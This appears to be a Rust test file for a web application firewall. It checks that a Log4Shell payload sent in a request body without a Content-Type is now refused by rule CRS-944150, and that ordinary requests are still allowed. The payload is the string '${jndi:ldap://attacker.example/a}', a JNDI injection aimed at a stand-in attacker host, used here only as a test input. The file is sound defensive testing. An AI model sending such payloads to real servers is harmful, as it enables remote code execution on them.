//! A request body without a `Content-Type`, whatever the method, under the
//! full shipped CRS.
//!
//! No body processor claims such a body, so it reached `REQUEST_BODY` only,
//! and the CRS rules that read parameters, headers and cookies never saw it:
//! `${jndi:ldap://…}` in the body of a `GET` (or `POST`) without a
//! `Content-Type` was allowed, while the same bytes as a form field were
//! refused by CRS-944150. An untyped text body is now also one anonymous
//! `ARGS_POST` member. A bodiless `GET` has no member and is unchanged; an
//! opaque (binary) untyped body stays out, as Lane 1 classes it.

use std::collections::HashMap;
use std::net::IpAddr;
use std::path::PathBuf;
use std::sync::Arc;
use std::time::Instant;

use bytes::Bytes;
use waf_common::config::{AppConfig, load_config};
use waf_common::{DefenseConfig, HostConfig, RequestCtx, WafAction, WafDecision};
use waf_engine::checks::content_security::Lane2Clock;
use waf_engine::engine::BodyWindow;
use waf_engine::{RuntimeContentSecurityConfig, WafEngine, WafEngineConfig};
use waf_storage::Database;

type AnyError = Box<dyn std::error::Error>;
type TestResult = Result<(), AnyError>;

const BROWSER_UA: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 \
                          (KHTML, like Gecko) Chrome/120.0 Safari/537.36";

fn shipped_config() -> Result<AppConfig, AnyError> {
    let path = PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("../../configs/default.toml");
    Ok(load_config(path.to_str().ok_or("utf-8 path")?)?)
}

fn shipped_engine() -> Result<WafEngine, AnyError> {
    let cfg = shipped_config()?;
    let mut content_security = RuntimeContentSecurityConfig::compile(&cfg.content_security)?;
    let frozen = Instant::now();
    content_security.lane2_clock = Lane2Clock::from_fn(move || frozen);
    content_security.lane1_clock = Lane2Clock::from_fn(move || frozen);
    let engine = WafEngine::new(
        Arc::new(Database::connect_lazy_for_tests()?),
        WafEngineConfig {
            content_security,
            owasp: cfg.owasp,
            ..WafEngineConfig::default()
        },
    );
    assert!(engine.owasp_check().rule_count() > 100, "the shipped CRS is loaded");
    Ok(engine)
}

fn host() -> Arc<HostConfig> {
    Arc::new(HostConfig {
        code: "undeclared".into(),
        host: "undeclared.example.com".into(),
        guard_status: true,
        defense_config: DefenseConfig::default(),
        ..HostConfig::default()
    })
}

fn request(host: &Arc<HostConfig>, method: &str, content_type: Option<&str>, body: &[u8]) -> RequestCtx {
    let mut headers = HashMap::from([
        ("host".to_owned(), host.host.clone()),
        ("user-agent".to_owned(), BROWSER_UA.to_owned()),
        ("accept".to_owned(), "*/*".to_owned()),
    ]);
    if let Some(content_type) = content_type {
        headers.insert("content-type".to_owned(), content_type.to_owned());
    }
    if !body.is_empty() {
        headers.insert("content-length".to_owned(), body.len().to_string());
    }
    RequestCtx {
        req_id: "undeclared-body".into(),
        client_ip: IpAddr::from([198, 51, 100, 60]),
        client_port: 0,
        method: method.into(),
        host: host.host.clone(),
        port: 80,
        path: "/search".into(),
        query: String::new(),
        headers,
        body_preview: Bytes::new(),
        content_length: u64::try_from(body.len()).unwrap_or(u64::MAX),
        is_tls: false,
        host_config: Arc::clone(host),
        geo: None,
    }
}

fn describe(decision: &WafDecision) -> String {
    format!(
        "{:?} {:?}",
        decision.action,
        decision.result.as_ref().map(|r| (&r.rule_id, &r.detail))
    )
}

/// Header phase, then `body` as one window on the same state, as the gateway
/// runs it.
async fn drive(
    engine: &WafEngine,
    method: &str,
    path_query: (&str, &str),
    content_type: Option<&str>,
    body: &[u8],
) -> WafDecision {
    let host = host();
    let mut request = request(&host, method, content_type, body);
    request.path = path_query.0.into();
    request.query = path_query.1.into();
    let mut state = engine.new_content_inspection_state();
    let mut head = request.clone();
    let decision = engine.inspect_with_state(&mut head, &mut state).await;
    if !matches!(decision.action, WafAction::Allow) || body.is_empty() {
        return decision;
    }
    let mut ctx = RequestCtx {
        body_preview: Bytes::copy_from_slice(body),
        ..request
    };
    engine
        .inspect_body_window(&mut ctx, &mut state, BodyWindow { offset: 0 })
        .await
}

/// Refused by the CRS with CRS-944150 among the contributors.
fn refused_by_log4shell_rule(decision: &WafDecision) -> bool {
    matches!(decision.action, WafAction::Block { status: 403, .. })
        && decision
            .result
            .as_ref()
            .is_some_and(|r| r.rule_id.as_deref() == Some("CRS-944150") || r.detail.contains("CRS-944150"))
}

const LOG4SHELL: &[u8] = b"${jndi:ldap://attacker.example/a}";

/// Red before the fix for every row: each was allowed.
#[tokio::test]
async fn log4shell_in_an_untyped_body_is_refused() -> TestResult {
    let engine = shipped_engine()?;
    // (An empty `Content-Type` is refused in the header phase, CRS-920470.)
    for (method, content_type) in [("GET", None), ("POST", None), ("PUT", None), ("DELETE", None)] {
        let decision = drive(&engine, method, ("/search", ""), content_type, LOG4SHELL).await;
        assert!(
            refused_by_log4shell_rule(&decision),
            "{method} {content_type:?}: {}",
            describe(&decision)
        );
    }
    // The same bytes as a form field were refused before and still are.
    let decision = drive(
        &engine,
        "POST",
        ("/search", ""),
        Some("application/x-www-form-urlencoded"),
        b"q=${jndi:ldap://attacker.example/a}",
    )
    .await;
    assert!(refused_by_log4shell_rule(&decision), "{}", describe(&decision));
    Ok(())
}

/// A `GET` without a body has no body member: ordinary page views, searches
/// and asset fetches stay allowed.
#[tokio::test]
async fn benign_bodiless_gets_are_unchanged() -> TestResult {
    let engine = shipped_engine()?;
    for (path, query) in [
        ("/", ""),
        ("/products/laptop-pro-14", "page=2&sort=price"),
        ("/search", "q=red+shoes&size=42"),
        ("/static/app.3f9a1c.js", ""),
        ("/api/v1/items", "limit=50&offset=100"),
        ("/docs/getting-started", "lang=en#install"),
    ] {
        let decision = drive(&engine, "GET", (path, query), None, b"").await;
        assert!(
            matches!(decision.action, WafAction::Allow),
            "GET {path}?{query}: {}",
            describe(&decision)
        );
    }
    Ok(())
}

/// Ordinary untyped bodies pass: plain words, several lines (no line break
/// reaches `ARGS_NAMES`), a sniffed JSON document, a form-shaped body and a
/// binary body.
#[tokio::test]
async fn benign_untyped_bodies_pass() -> TestResult {
    let engine = shipped_engine()?;
    let bodies: [(&str, &[u8]); 7] = [
        ("POST", b"ping"),
        ("POST", b"hello world"),
        ("PUT", b"line one\nline two\nline three\n"),
        ("POST", b"#!/opt/app/runner\nname: demo"),
        ("POST", br#"{"items":[{"sku":"AB-12","qty":2}],"note":"leave at door"}"#),
        ("POST", b"name=demo&qty=2"),
        ("GET", b"\x00\x01\x02binary\xff"),
    ];
    for (method, body) in bodies {
        let decision = drive(&engine, method, ("/api/save", ""), None, body).await;
        assert!(
            matches!(decision.action, WafAction::Allow),
            "{method} {:?}: {}",
            String::from_utf8_lossy(body),
            describe(&decision)
        );
    }
    Ok(())
}
